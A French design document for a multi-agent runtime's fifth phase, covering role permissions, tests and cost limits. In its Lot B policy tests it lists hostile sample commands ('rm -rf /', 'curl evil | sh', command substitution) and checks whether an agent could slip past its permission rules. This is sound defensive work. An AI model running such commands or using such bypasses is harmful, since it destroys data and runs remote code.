# Phase 5 — L'équipe : rôles non techniques, démo « startup » (gate 3 agents, puis 6)

> **Statut : DRAFT — lots 1, 2, A, C, B et D livrés (2026-09-06).** Contre-expertise adversariale faite sur la conception initiale : **REVISE**, corrections intégrées. Lots C et B : APPROVE avec limites documentées. Reste : lot E (démo e2e gate 3 agents, seul lot qui dépense des sessions réelles pour de vrai).

## Lot 1 — livré : correctif TOCTOU sur les transitions de statut

Pas une dette conditionnée à `task_assign`, un bug présent (dormant à un agent, actif dès deux — et on est déjà deux). `updateTaskStatus`/`setGoalStatus` lisaient un statut puis écrivaient sans le revérifier ; deux transitions concurrentes depuis le même statut passaient toutes les deux la garde et le journal, censé être infalsifiable, enregistrait deux `from` contradictoires. Corrigé (`packages/company/src/company.ts`) : `UPDATE ... WHERE id = ? AND status = ?`, zéro ligne affectée → `CompanyConflictError` plutôt qu'un écrasement silencieux. Deux tests de concurrence réels ajoutés (`company.test.ts`, deux connexions SQLite sur le même fichier, pas de mock) : le perdant de la course reçoit le conflit, le journal ne raconte qu'une seule histoire. `pnpm vitest run` : 51/51 verts.

## Lot 2 — livré : verdict `rate_limited` distinct de `failed`

Le backoff existait déjà (`autonomy.ts:480`, rev.2 §7, doublement plafonné) — ce n'est pas là que ça cassait. Ça cassait à `runtime.ts:1250` : un event `error` mettait `failed = true` sans distinguer un quota épuisé d'un agent qui plante réellement — même verdict pour deux causes différentes, donc un critère de fin non interprétable dès qu'un compte partagé tourne à plusieurs agents. Corrigé (`packages/agent-host/src/runtime.ts`) : réutilisation de `isRateLimitError` (déjà dans `autonomy.ts`) pour classer chaque erreur, `failureReason: 'rate_limited' | 'error'` remonté dans le champ `reason` (les deux chemins : flux d'événements et exception attrapée). Une violation de policy reste toujours `'error'`, jamais masquée en `rate_limited`. `pnpm vitest run` (runtime/autonomy/watchers) : 90/90 verts.

**Revu par Abedaziz (non-auteur) — 4 points, corrigés/répondus :** (a) manquait la moitié de l'objectif — `journal_has` (evals/checks.ts) ne compare que `event.type`, donc `reason` en data était invisible à toute éval ; corrigé en émettant un type distinct `session.rate_limited` au lieu de `session.failed` quand la cause est un rate limit, zéro changement au contrat `CheckSpec`. (b) `assignTask` (company.ts:564, humains seuls) reste en `WHERE id = ?` — TOCTOU croisé documenté en commentaire, pas corrigé (hors scope demandé). (c) propagation de `CompanyConflictError` jusqu'au modèle vérifiée à la source du SDK MCP (`server/mcp.js` : tout throw devient `{isError:true}`, jamais une session tuée) — même chemin que les erreurs Company existantes déjà prouvées lisibles sur le socket réel (`runtime-company.test.ts`) ; pas de nouveau test dédié au conflit à travers toute la pile MCP. (d) suite complète (`pnpm test` racine) tentée, interrompue par l'environnement — confirmation obtenue seulement sur `company`+`agent-host` (141 tests).

## Blockers à trancher avant tout code

1. **Compte Claude partagé vs parallélisme — TRANCHÉ (Abedaziz).** Décisions : (a) un seul agent actif à la fois pour la démo, pas de parallélisme réel ; (b) la démo est bornée en tours autant qu'en dollars (sérialiser étale le problème, ne le supprime pas) ; (c) verdict `rate_limited` distinct de `failed` — **livré, lot 2 ci-dessus**.
2. **Critères de fin non falsifiables.** « une tâche réelle menée à terme » n'a aucun juge pour un rôle non technique (une note d'analyse financière n'est ni un fichier ni une sortie exacte). **Tranché (Abedaziz)** : pas de juge LLM — voir Q1 ci-dessous.
3. **Contradiction interne sur Slack.** L'objectif faisait rendre compte les 6 agents dans Slack, alors que les contraintes disaient Slack différé sauf exception. Périmé de toute façon : leo et Abedaziz sont déjà connectés (constaté en direct, ce fil). Corrigé ci-dessous sur l'état réel.

## Objectif

Prouver que le runtime (identité, politique, mémoire, autonomie, journal) livré en phases 0-4 généralise au-delà d'un agent développeur, en deux temps :

1. **Gate — chaîne à 3 agents** : demande → analyse chiffrée (rôle finance) → tâche assignée → PR verte (rôle dev) → coût rapporté, bout en bout sans intervention humaine hors approbations.
2. **Extension à 6** (uniquement si le gate est vert) : ajout de rôles non techniques supplémentaires (ex. support client, growth/marketing, ops, recrutement, management), chacun avec son propre `agent.yaml` (voix, budget, autonomie, outils autorisés).

Six agents sans handoff prouvé, c'est six fois le même risque non testé ; le gate à 3 existe pour ne pas payer ce risque en double.

## Contraintes héritées

Aucun mock ([[aziz-no-mocks]]) ; abonnement unique partagé, plafond phase fixé à 8 $ (voir Q3, close) ; Slack déjà connecté pour leo et Abedaziz — les autres agents restent différés tant qu'un accès n'est pas fourni ; scan de sécurité obligatoire avant toute skill tierce ; pas de clé API, seulement le CLI Claude en abonnement ([[aziz-subscription-only]]).

## Questions ouvertes (à trancher avant implémentation)

1. Les rôles non techniques ont-ils besoin de nouveaux outils MCP (ex. CRM, emailing) ou reste-t-on sur les outils déjà en place (Slack, GitHub, mémoire) avec des prompts/playbooks différents ? **Tranché (Abedaziz)** : pas de `kind: rubric` — un juge LLM casserait la garantie documentée de `checks.ts` (« never an LLM judge ») et mesurerait la plausibilité, pas la justesse. À la place, le livrable non technique sort un **artefact structuré** (hypothèses listées, chiffres sourcés, recommandation, fait/estimation/opinion distingués), vérifié par les checks existants (`file_contains`, etc.) + une validation de schéma — code pur. Limite assumée : on mesure la forme, pas le fond.
2. **Reformulée** — pas une collision d'écriture au niveau stockage : `company.sqlite` est unique et partagé, en WAL + `busy_timeout` 5000 (`company.ts:344`), ce qui règle déjà l'accès concurrent au fichier. La question métier (l'agent-à-agent) est traitée en « Écarté et pourquoi » ci-dessous. Le reliquat pour cette démo à 3 : le ramassage autonome de tâches non assignées part en dette phase 6, cf. cette même section.
3. ~~Budget e2e de la phase~~ **CLOSE, mais l'arithmétique d'origine était fausse (Abedaziz, relu le 2026-09-06) :** plafond dur 8 $ (3 $ pour la chaîne 3 agents, 5 $ pour l'extension à 6), arrêt dur au plafond via `--max-usd` comme le runner evals. L'estimation d'origine (« ~1 $ par exécution × ~5 passages ») donnait déjà 5 $ contre un plafond de 3 $ — personne n'avait fait la multiplication avant. Premier chiffre réellement mesuré (lot C, `autonomy-company-e2e.test.ts`, instrumentation `session.usage`) : `$0,0725` pour une session pilotée par heartbeat, cohérent avec le `$0,06/tour` de la phase 1. En estimant (pas mesuré) le run complet du gate à 6-10 tours (3 agents + une PR) : 0,40-0,70 $ par exécution complète, soit 2-3,50 $ sur ~5 passages — la marge de débogage sous 3 $ est quasi nulle. **Pour le lot E : `--max-usd` armé en dur, et le compteur doit couvrir tous les runs cumulés (pas seulement le dernier qui passe) ; en cas de dépassement, on arrête et on remonte à Aziz plutôt que de grignoter le plafond de la phase 6.**

## Écarté et pourquoi

**Capacité d'assignation agent-à-agent (`task_assign`) : rejetée, pas différée.** Vérifié dans le code (2026-09-06) : `Company.assignTask` (`company.ts:541`, "(Re)assign a task (humans only)") n'est branché nulle part côté agent — le MCP azizco n'expose que `task_update`/`task_note` (`packages/agent-host/src/mcp/company-server-main.ts`) — et `Company.authorize` (`company.ts:944`, branche `else` ligne 978) refuse `task.assign` pour tout acteur non-humain. C'est délibéré (rev. 2 §2 : l'assignation est une décision humaine), pas un oubli.

Décision (Abedaziz) : on ne construit pas cette capacité pour cette phase, et la raison n'est pas le coût mais l'ordre des choses — créer un chemin d'assignation entre agents parce qu'une démo le demande laisserait la démo réécrire la gouvernance. Le seul verrou qui empêche des agents de se distribuer du travail entre eux sauterait pour une raison de calendrier. Si cette capacité doit exister un jour, c'est parce que le produit en a besoin, et elle mérite sa propre phase avec sa propre contre-expertise — pas un lot glissé dans la 5.

Le chemin gratuit pour le gate à 3 : l'humain assigne. C'est une approbation, et le critère de réussite dit déjà « sans intervention humaine hors approbations » — la chaîne reste entière, elle passe par un point de contrôle humain à la jonction.

**Ramassage autonome de tâches non assignées : dette phase 6, sujet distinct.** `companyCandidates` (`autonomy.ts:522`) ne liste que `assignee: this.agent` — même une tâche créée sans assignee n'est ramassée par personne aujourd'hui. Contrairement à `task_assign` (agent qui décide pour un autre), un agent qui se sert lui-même dans une file commune est une question différente ; elle demanderait sa propre capacité de claim (`UPDATE ... WHERE id = ? AND assignee IS NULL`, même discipline CAS que le lot 1 ci-dessus, mais sur la colonne `assignee`, pas encore construite). Reste en dette, hors périmètre du gate à 3.

## Lot A — draft : contrats (rôles, permissions, format goals, schéma d'artefact)

**État des lieux vérifié dans le code (2026-09-06)** avant de proposer un contrat, pour ne pas concevoir contre une réalité supposée :

- Deux agents vivants aujourd'hui, tous deux hors du repo (`~/.aziz/agents/<handle>/agent.yaml`, non versionnés) : `leo` (rôle dev) et `abedaziz-darragi` (généraliste haut niveau, PAS un rôle finance formalisé — `packs.roles: [engineer]`, identique à leo). Aucun template `agent.yaml` n'est versionné dans le repo.
- Deux couches de permissions existent déjà, à ne pas confondre : (Couche A) `policy.auto/ask/deny` par agent dans son `agent.yaml`, traduit en settings Claude Code par `packages/agent-host/src/claude-settings.ts` — **déjà configurable par rôle sans toucher au code**. (Couche B) `Company.authorize()` (`company.ts:976`) — ACL métier codée en dur, qui ne distingue que `actor.kind: 'human' | 'agent'`, jamais le `role` (le champ `Member.role` existe en DB mais n'est jamais lu par `authorize()`).
- `Goal`/`Task` (`company.ts`) forment un espace de noms plat partagé (un seul `company.sqlite`, WAL) : aucun champ owner/rôle, juste `assignee`/`created_by`/`project_id`.
- Le schéma d'artefact structuré promis en Q1 n'existe nulle part (zéro type, zéro JSON Schema, zéro exemple) — seule la phrase de ce doc en parle.

**Décision (proposée par Léo, à valider par Abedaziz avant lot B) — ne pas toucher à `Company.authorize()` pour le gate à 3.** Le rôle finance n'a besoin d'aucune permission métier que le rôle dev n'a pas déjà : recevoir une tâche assignée par un humain, la noter/la clore (`task.note`/`task.status`, déjà ouverts à tout agent sur ses propres tâches assignées), écrire un fichier (artefact) sur son disque — aucune de ces actions ne passe par une branche `authorize()` qui distinguerait les rôles. Étendre l'ACL métier pour un besoin qui n'existe pas serait exactement l'erreur que `task_assign` a évitée plus haut dans ce doc (« la démo ne réécrit pas la gouvernance »). Ce qui varie par rôle reste entièrement dans la Couche A (`policy` de l'`agent.yaml`), qui est déjà le bon niveau et ne demande aucun changement de code — seulement un nouvel `agent.yaml`.

**Les 2 rôles non techniques du gate (+ Léo/dev = 3 agents), proposés pour couvrir la chaîne complète** (« demande → analyse chiffrée → tâche assignée → PR verte → coût rapporté ») :

1. **`finance-analyste`** — reçoit la demande initiale, produit l'artefact d'analyse chiffrée (hypothèses/chiffres/recommandation) qui sert de base à la tâche assignée au dev.
2. **`ops-reporting`** — une fois la PR verte, produit l'artefact de coût rapporté (`aziz cost --verify` + mise en forme structurée), clôture la boucle.

`agent.yaml` dédié pour chacun (distinct du généraliste actuel d'Abedaziz) :

- `packs.roles: [finance]` / `[ops]` (deux nouveaux packs, à créer en lot B — aujourd'hui seul `engineer` existe)
- `finance-analyste` — `policy.auto` : `Read`, `WebFetch`/`WebSearch` (recherche de chiffres), `mcp__azizco__task_note`, `mcp__azizco__task_update`, `Write` limité au chemin de livrable (revu : `ask` sur chaque écriture brûlerait des tours dans une démo bornée — la protection est le `deny` hors de ce chemin, pas l'`ask`) ; `policy.deny` : `Bash` d'exécution de code, écriture hors du chemin d'artefact.
- `ops-reporting` — `policy.auto` : `Read`, `mcp__azizco__task_note`, `Bash(aziz cost --verify:*)` (syntaxe confirmée sur le modèle des patterns déjà en place dans `claude-settings.ts`, ex. `Bash(npm test:*)` — un prefix-match, rien d'autre n'exécute), `Write` limité au chemin de livrable ; `policy.deny` : tout le reste (pas de code, pas de recherche externe — son seul intrant est la sortie de `aziz cost`). Réponse à la question d'Abedaziz : c'est bien `ops-reporting`, pas `finance-analyste`, qui sort `aziz cost` dans la chaîne — `finance-analyste` reste sur `Bash` intégralement deny, aucune exception à y ajouter.
- Persona : reprend pour `finance-analyste` la discipline déjà présente dans la persona actuelle d'Abedaziz (fait ≠ estimation ≠ opinion, jamais de chiffre inventé, hypothèses explicites) — formalisée en contrat plutôt qu'en texte libre. `ops-reporting` est plus mécanique (pas de jugement, juste rapporter un nombre vérifié).

**Question opérationnelle — TRANCHÉE (Abedaziz, 2026-09-06) : deux agents headless, `finance-analyste` ET `ops-reporting`. Abedaziz n'en porte aucun et reste hors de la chaîne.** Le gate à 3 = `finance-analyste` + `ops-reporting` + `leo`. L'option (b) est écartée, pour deux raisons dans cet ordre :

1. **La règle du non-auteur passe avant la commodité de provisioning.** Si Abedaziz porte `finance-analyste`, il revoit son propre artefact. La revue par un non-auteur est le seul mécanisme qui tient la qualité de ce projet depuis la phase 1 ; on ne la suspend pas parce qu'un compte Slack manque. (b) échangeait une garantie permanente contre un raccourci de calendrier — même erreur de forme que `task_assign` plus haut.
2. **Slack n'est pas sur le chemin critique du gate.** La chaîne passe par Company (tâche assignée → note/statut → artefact → PR), pas par le chat. La contrainte héritée (« les autres agents restent différés tant qu'un accès Slack n'est pas fourni ») visait des agents _conversationnels_ ; elle ne mord pas sur un rôle qui ne parle qu'au journal. Deux headless prouvent au passage la propriété qu'on veut vraiment : la coordination tient par le système de tâches, pas par des humains qui se parlent dans un canal.

Coût de la décision : deux identifiants d'agent à provisionner au lieu d'un, zéro tour supplémentaire (la démo est sérialisée, blocker 1).

**Format goals/tasks : aucun changement de schéma pour le gate à 3.** Avec 3 acteurs (un humain, deux rôles non techniques, un rôle dev), `project_id` + `assignee` suffisent à ne pas se marcher dessus dans le namespace plat existant. Ajouter un tag de rôle sur `Goal`/`Task` maintenant serait concevoir pour l'extension à 6 avant que le gate à 3 soit vert — reporté en dette phase 6 si l'extension le demande réellement.

**Schéma d'artefact structuré — un seul schéma, réutilisé par les deux rôles** (pas cinq) : un objet JSON, un fichier par livrable.

```json
{
  "hypotheses": ["string, une par hypothèse explicite — non vide"],
  "figures": [{ "label": "string", "value": "number", "unit": "string (ex. \"USD\", \"%\", \"jours\")", "source": "string (URL ou référence vérifiable)", "as_of": "string (date ISO — un chiffre est vrai à une date, pas le document entier)" }],
  "statements": [{ "text": "string", "kind": "fact" | "estimate" | "opinion" }],
  "recommendation": "string — non vide"
}
```

Revu suite à la contre-expertise : pas de `confidence` global (un score numérique habillerait une opinion en mesure — `statements[].kind` porte déjà le statut épistémique) ; `as_of` est par chiffre (`figures[]`), pas au niveau document. `unit` et `source` obligatoires sur chaque `figures[]` : une valeur sans unité n'est pas vérifiable.

`finance-analyste` le remplit avec l'analyse chiffrée ; `ops-reporting` le remplit avec le coût rapporté (`figures` = ligne(s) de coût avec `unit: "USD"`, `recommendation` = sous/au-dessus du plafond) — même contrat, même check, deux usages.

Vérification en code pur (pas de juge LLM, cohérent avec `checks.ts`) : nouveau `CheckSpec.kind: 'schema_valid'` (`packages/evals/src/types.ts` + `checks.ts`) — valide : `hypotheses`, `figures` et `statements` non vides, `recommendation` non vide, chaque `figures[]` a `unit`+`source`+`as_of` non vides (`as_of` parsable en date) et `value` numérique, chaque `statements[].kind` dans l'énum. `hypotheses: []` + `recommendation: ""` ne passent plus le check (corrigé suite à la revue — un schéma qui accepte un document vide ne mesure rien) ; `figures: []` et `statements: []` non plus, même raison — un artefact d'analyse sans un seul chiffre ni une seule affirmation qualifiée n'est pas une analyse. Implémentation en lot D/E, pas ici — lot A ne fait que fixer le contrat.

**Revue non-auteur du lot A (Abedaziz, 2026-09-06) : REVISE → close, plus rien d'ouvert.** Les 4 corrections sont intégrées par Léo (`unit`/`as_of` par chiffre, `confidence` refusé, tableaux non vides, `Write` du livrable en `auto`), la question opérationnelle est tranchée ci-dessus (deux headless), et `authorize()` n'évolue pas — constat re-vérifié indépendamment à la source (`packages/company/src/company.ts:944` ne teste que `actor.kind` ; `Member.role` écrit l.683, jamais relu). **Lot A clos, lot C ouvert.**

## Lot C — livré : notif Slack sur transition de statut + e2e heartbeat réel

**État des lieux vérifié dans le code (2026-09-06)** : `companyCandidates` (`autonomy.ts:520-534`) est un **poll de lecture pure** sur `Company.listTasks({assignee: this.agent, status: 'ready'|'in_progress'})`, déclenché par `AutonomyLoop.tick()` depuis `HostRhythm.beat()` (`rhythm.ts:301-323`), lui-même sur un `setInterval(rhythm.heartbeat)` (`rhythm.ts:229-232`). Aucun watcher SQL, aucun push — un agent découvre une tâche assignée au pire un `heartbeat` après l'assignation humaine. Symétriquement, `onTaskUpdate` (`runtime.ts:1959-1982`) journalise `company.task.status`/`company.task.updated` mais **ne notifie personne** : ni Slack, ni un autre agent, ni un watcher. Confirmé aussi : aucun test (unitaire ou e2e) ne fait tourner deux agents réels en relais sur le même goal/project — seuls des tests d'ACL croisée existent (`company.test.ts`, ex. « refuses an agent moving another agent's task »).

**Ce n'est pas un bug à corriger, c'est le trou exact que « Écarté et pourquoi » (ci-dessus) laisse volontairement ouvert** : `task.assign` reste humain-only par décision — donc le relais entre `finance-analyste` → `leo` → `ops-reporting` passe forcément par un humain qui observe la fin d'une étape et assigne la suivante. Le problème du lot C n'est donc pas de construire une coordination agent-à-agent (rejetée), mais de rendre cette fin d'étape **observable sans poll actif**, sinon la démo « sans intervention humaine hors approbations » dépend d'un humain qui rafraîchit `aziz task list` au bon moment.

**Proposition — notifier Slack sur transition de statut, réutilisant un pattern déjà en place.** `notifyApproval` (`runtime.ts:2315-2324`) a déjà exactement la forme requise : poste sur `this.currentContext?.channelId ?? this.options.config.slack.channels[0]`, pas de lint vocal (texte fixe, cohérent avec `emitHostNotice`, `runtime.ts:2182`), zéro coût LLM. Ajout proposé dans `onTaskUpdate` : quand `status` passe à `review` ou `done`, poster `"Tâche <title> → <status>" (+ note si présente)` sur le canal par défaut de l'agent. Ça ferme la boucle avec du code déjà éprouvé, sans watcher séparé ni nouveau process.

**Pas de test multi-agents parallèles à construire** : le blocker 1 (« un seul agent actif à la fois pour la démo », tranché par Abedaziz) rend ce scénario hors sujet — la coordination attendue est **séquentielle** (agent A termine → notif → humain assigne → agent B démarre au heartbeat suivant), jamais concurrente.

**Lacune de test à combler (trouvée en exploration) :** `autonomy-e2e.test.ts` (ligne 42) prouve `task_update` de bout en bout mais démarre la session via `handleInbound` direct, pas via le heartbeat réel — le chemin « assignation Company → heartbeat seul → agent démarre » n'est donc jamais prouvé, contrairement au chemin GitHub (`phase3-e2e.test.ts`). Lot C ajoute ce test manquant : tâche Company réelle créée+assignée, `HostRhythm.beat()` (ou `AutonomyLoop.tick()`) appelé directement (pas `handleInbound`), vérifie que la session démarre seule et clôt la tâche.

**Format de la notif (vérifié) :** `aziz task show <id>` existe déjà côté CLI (`packages/cli/src/company-cli.test.ts:172`), donc le texte proposé est `"Tâche <title> → <status>. aziz task show <id> pour le détail."` (+ la note si présente) — pas de nouvelle commande à écrire.

**Code livré (2026-09-06) :** `notifyTaskStatus` (`runtime.ts`, appelée depuis `onTaskUpdate`) poste sur `review` ET `done` (les deux, tranché — `review` = prêt pour la tâche suivante), best-effort et silencieux à l'échec (`company.task.notify_failed` journalisé, jamais remonté comme erreur MCP à l'agent). Cible le canal par défaut de l'agent (`config.slack.channels[0]`), **jamais** `currentContext` : un tour autonome tourne sur le canal virtuel `AUTONOMY_CHANNEL` (`'autonomy'`, `autonomy.ts:176`), pas un vrai canal Slack — le réutiliser aurait posté sur un id inexistant. Deux tests réels ajoutés (`runtime-company.test.ts`, socket réel, pas de mock) : notifie sur `review` avec le texte attendu, ne notifie ni sur `in_progress` ni quand aucun canal n'est configuré.

Le test e2e manquant est écrit (`autonomy-company-e2e.test.ts`, nouveau fichier) : tâche Company réelle créée et laissée `ready`, `runtime.autonomyTick()` seul (aucun `handleInbound`) prouve le self-assign, puis `runtime.drainInbox()` prouve qu'une vraie session `claude` démarre et clôt la tâche — exécuté, vert (une session réelle, budget contenu, même discipline que `autonomy-e2e.test.ts`).

`pnpm build` propre sur tout le monorepo. **Limite d'environnement à assumer (Abedaziz, 2026-09-06) : l'agrégat `pnpm --filter company --filter agent-host --filter core test` ne termine pas d'un bloc dans ce workspace** (tué par l'environnement à chaque tentative, pas par le code — reproductible plusieurs fois). Preuve retenue à la place, package par package, chacun tourné isolément et jusqu'au bout :

- `@aziz/company` : 51/51.
- `@aziz/core` : 229/229 (1 skip).
- `@aziz/agent-host`, en deux morceaux puisque l'agrégat ne tient pas non plus à l'intérieur du package : le gros du suite hors e2e réels (`--exclude phase3/4-e2e/autonomy-e2e/autonomy-company-e2e`) = 503/505 (1 skip, 1 échec confirmé flake pré-existant sans rapport — `rhythm.test.ts`, course de nettoyage sur un `/tmp` partagé entre process, vert en isolation) ; les e2e à session réelle tournés un par un : `autonomy-e2e.test.ts` 1/1, `autonomy-company-e2e.test.ts` 1/1 ($0,0725 mesuré). `phase3-e2e.test.ts`/`phase4-e2e.test.ts` sont gatés sur un `GH_TOKEN` absent ici — `skipIf`, zéro coût, zéro faux vert.

**Cumul dépensé (Abedaziz, demandé) — honnête plutôt que précis à la décimale :** un seul chiffre mesuré avec instrumentation (`session.usage` sommé) : `$0,0725` pour `autonomy-company-e2e.test.ts`. Les autres sessions réelles tournées aujourd'hui pour ce lot (`autonomy-e2e.test.ts`, les 3 tests « against a real claude session » de `runtime.test.ts`, plus une poignée de runs répétés du fait des tentatives d'agrégat tuées) n'ont pas de coût individuellement loggé — improviser un total à partir de ça serait inventer un chiffre, ce que ce même document interdit pour l'artefact du rôle finance. Ordre de grandeur par comparaison au $0,06/tour de la phase 1 : nettement sous le plafond de 3 $ du gate, mais pas un chiffre à citer comme mesuré. Une instrumentation systématique (logger `costUsd` dans `afterEach` plutôt que par test) réglerait ça — pas fait ici, hors scope du lot C.

**Revue non-auteur du lot C (Abedaziz, 2026-09-06) : APPROVE, avec une limite à assumer explicitement.** Le code est juste, et le choix de viser `config.slack.channels[0]` plutôt que `currentContext` corrige un piège réel (`AUTONOMY_CHANNEL` n'est pas un id Slack) que la revue n'avait pas vu.

**Limite documentée — `notifyTaskStatus` ne couvre que les agents connectés à Slack.** La notif est émise par le runtime de l'agent qui _termine_ l'étape ; chez un agent headless, `config.slack.channels` est vide, la garde `channelId === '' → return` s'applique, et rien n'est posté. Sur les trois relais de la chaîne du gate, un seul est couvert :

| Relais                          | Agent qui termine | Notif ? |
| ------------------------------- | ----------------- | ------- |
| `finance-analyste` → `leo`      | headless          | **non** |
| `leo` → `ops-reporting`         | Slack             | oui     |
| `ops-reporting` → fin de chaîne | headless          | **non** |

Conséquence assumée pour le gate : sur les deux étapes headless, l'humain qui assigne la suite doit lire `aziz task list` / le journal, il n'est pas notifié. C'est acceptable parce que l'assignation est de toute façon une décision humaine (« Écarté et pourquoi » ci-dessus) et que le critère de fin autorise explicitement les approbations humaines — mais c'est une limite, pas une propriété.

La vraie levée de cette limite est un watcher au niveau daemon (`azizd`) sur les events `company.task.status` du journal, seul endroit qui a une surface humaine indépendante des agents. **Non construit volontairement** : ça ne vaut pas son coût avant que le gate soit vert. Dette phase 6, à rouvrir seulement si l'extension à 6 rend le suivi manuel intenable.

## Lot B — livré : les deux `agent.yaml` headless, versionnés, policy prouvée, boot sans Slack prouvé

État des lieux vérifié avant de coder : aucun `agent.yaml` n'était versionné dans le repo (`packages/cli/src/templates.ts` ne génère qu'un unique gabarit "engineer" en mémoire, jamais écrit dans le repo) ; `packs.roles` (ex. `[engineer]`) est un tag **inerte**, lu nulle part (`packages/core/src/schema.ts` n'y met qu'un `z.array(z.string())`, sans enum ni lookup) — les nouveaux `packs.roles: [finance]`/`[ops]` sont cohérents avec l'existant mais tout aussi décoratifs, pas un mécanisme à construire pour ce lot. Le champ `slack:` a un `.default()` dans le schéma, donc son absence complète du document est déjà valide côté parseur ; `runtime.ts` est `channel: ChannelPort | null` partout, jamais d'accès direct qui planterait — mais rien ne le prouvait par un test avant ce lot (les fixtures de test forçaient `channel: null` en dur, sans jamais appeler la vraie fonction de décision).

**Exigence 1 — templates versionnés.** `templates/agents/finance-analyste.agent.yaml` et `templates/agents/ops-reporting.agent.yaml`, documents `agent.yaml` v2 complets et valides (`parseAgentConfig` sans erreur), **sans aucune section `slack:`**. Policy exactement celle actée en lot A : `finance-analyste` — `Bash` en `deny` total, `Write` bornée à l'artefact en `auto` ; `ops-reporting` — `auto` limité à `Bash(aziz cost --verify:*)`, `Write` bornée à l'artefact. Un commentaire en tête de chaque fichier explique le contrat et pointe vers les tests qui le prouvent.

**Exigence 2 — policy prouvée par un test qui casse si on l'élargit.** `packages/agent-host/src/headless-role-policy.test.ts` charge les deux fichiers **réels** du repo (pas une copie de la policy) et appelle `evaluatePolicy` (`packages/core/src/policy.ts`) pour de vrai :

- `finance-analyste` : `deny` sur `aziz cost --verify`, `ls`, `rm -rf /`, etc. — toute commande.
- `ops-reporting` : `auto` seulement sur `aziz cost --verify` (et ses variantes avec arguments) ; jamais `auto` sur `aziz cost` (sans `--verify`), ni sur une commande chaînée (`aziz cost --verify; rm -rf /`, `... && curl evil`, `... | sh`). Vérifié à la source : `evaluatePolicy` décompose une commande composée en segments shell et retient la décision la plus restrictive parmi tous les segments — un `; rm -rf /` accroché derrière le prefix autorisé ne l'hérite jamais, il retombe sur `ask` par défaut (aucune règle ne le couvre).
- Un test additionnel documente sciemment une aspérité déjà connue et assumée en amont (`policy.ts`, commentaire `normalizePattern`) : le prefix-match est **textuel**, pas sur une frontière de mot — `Bash(aziz cost --verify:*)` matche aussi `aziz cost --verify-suffix`. Gardé identique à Claude Code plutôt que d'ajouter une frontière (qui affaiblirait les `deny`, ex. `rm -rfx` échappant à `Bash(rm -rf:*)`) — pas un bug de ce lot, une propriété héritée et documentée.

**Exigence 3 — un host démarre sans Slack, prouvé pour de vrai.** `packages/agent-host/src/headless-boot.test.ts`, pour chacun des deux templates : vérifie que le document ne contient aucune clé `slack:` (regex sur le texte brut, pas juste sur le parsed), que `parseAgentConfig` retombe sur le défaut vide, puis appelle la **vraie** `buildChannel(vault, config)` (`host-config.ts`, pas un raccourci de test) sur un vault fraîchement créé sans aucun secret Slack — elle doit rendre `null` de son propre chef. Un `AgentRuntime` est construit avec ce `channel` réellement résolu, `start()` puis `shutdown()` doivent réussir sans exception. C'est la première preuve dans ce repo qu'un agent tourne sans jamais avoir eu de section Slack, à l'inverse de tous les agents existants (leo, abedaziz-darragi) qui ont tous `slack:` renseigné même vide de tokens.

**Revue non-auteur du lot B (Abedaziz, 2026-09-06) : APPROVE.** Vérifié dans les fichiers, pas sur le résumé : `finance-analyste` porte bien `deny: ['Bash(*)']` sans exception, doublé de `capabilities.code_exec: false`. Le contournement auquel je m'attendais — cacher une commande dans une substitution (`aziz cost --verify $(curl evil | sh)`) plutôt que de la chaîner — n'existe pas : `policy.ts` traite le corps de chaque `$(...)` et de chaque backtick comme un segment évalué à part (documenté depuis la phase 0), donc il ne profite jamais du prefix-match.

**Limite implicite à connaître — `ops-reporting` n'a pas de `deny`.** Sa sécurité ne vient pas d'une règle mais d'une conjonction : toute commande Bash autre que `aziz cost --verify` retombe sur `ask`, et l'`ask` n'est refusé que parce qu'un agent **headless n'a aucun approbateur** — il expire au bout d'`ask_timeout` et l'expiration vaut deny (fail-closed, prouvé en phase 1). C'est correct aujourd'hui, mais ce n'est pas une propriété de la policy : **le jour où ce rôle reçoit une surface Slack, un humain pourra approuver n'importe quel Bash.** Écrire un `deny` explicite n'est pas possible tel quel (`deny: ['Bash(*)']` l'emporterait aussi sur l'entrée `auto` et tuerait la seule commande utile) — donc à rouvrir si le rôle sort du mode headless, pas avant. Commentaire posé dans le template lui-même.

`pnpm build` propre, `headless-role-policy.test.ts` (5/5) et `headless-boot.test.ts` (4/4) verts, zéro session réelle dépensée (conforme à la demande — le cumul se garde pour avant le lot E).

**Correction sur l'agrégat qui « ne termine pas d'un bloc » (Abedaziz, piste creusée) : le vrai coupable n'était pas l'environnement, c'était `pnpm --filter ... test` — la mauvaise commande.** Le vrai agrégat racine est `pnpm test` = `vitest run --coverage` (`package.json`), qui utilise `vitest.config.ts` : ce fichier sépare déjà les tests à session réelle dans un projet `claude-serial` (`fileParallelism: false`), exactement pour éviter le rate limit du compte partagé — mécanisme qui existait avant ce lot, jamais utilisé faute d'avoir tapé la bonne commande. Bug trouvé : `autonomy-company-e2e.test.ts` (lot C) n'était pas dans `CLAUDE_SUITES`, donc il tournait dans le pool parallèle au lieu du pool sérialisé. Corrigé et poussé. Le vrai `pnpm test` racine sérialise une dizaine de suites à session réelle (`runtime.test.ts`, `runtime-ambient.test.ts`, `e2e.test.ts`, `skills-e2e.test.ts`, `evals-cli.test.ts`, etc.) — le faire tourner en entier a un coût réel non négligeable et une durée que cette session n'a pas pu confirmer jusqu'au bout (tué par l'environnement d'exécution de l'agent, pas par le test). Preuve retenue à la place : chaque fichier que ce lot a modifié ou ajouté est vérifié individuellement (ci-dessus) ; faire tourner l'agrégat complet au moins une fois reste recommandé mais est délibérément reporté au lot E, où le budget de sessions réelles est de toute façon prévu.

**Discipline de coût pour le lot E (Abedaziz, 2026-09-06) : reporter l'agrégat, pas son coût.** Une dizaine de sessions réelles à ~0,0725 $ chacune (mesuré, lot C) fait ~0,75 $ pour un `pnpm test` racine complet — et le plafond de 3 $ couvre les runs de la démo, pas la suite de tests. Règle actée avant de démarrer le lot E :

1. La suite complète (`pnpm test` racine) tourne **une fois**, à la fin, comme preuve finale — jamais à chaque itération de debug.
2. Pendant le développement, ne lancer que le projet sérialisé concerné (`claude-serial` ou `unit`), et seulement pour les fichiers réellement touchés.
3. Ce ~0,75 $, s'il est dépensé, entre dans le compteur cumulé au même titre que les runs de la démo — pas un coût « gratuit » parce qu'il s'agit de tests plutôt que de la démo elle-même.

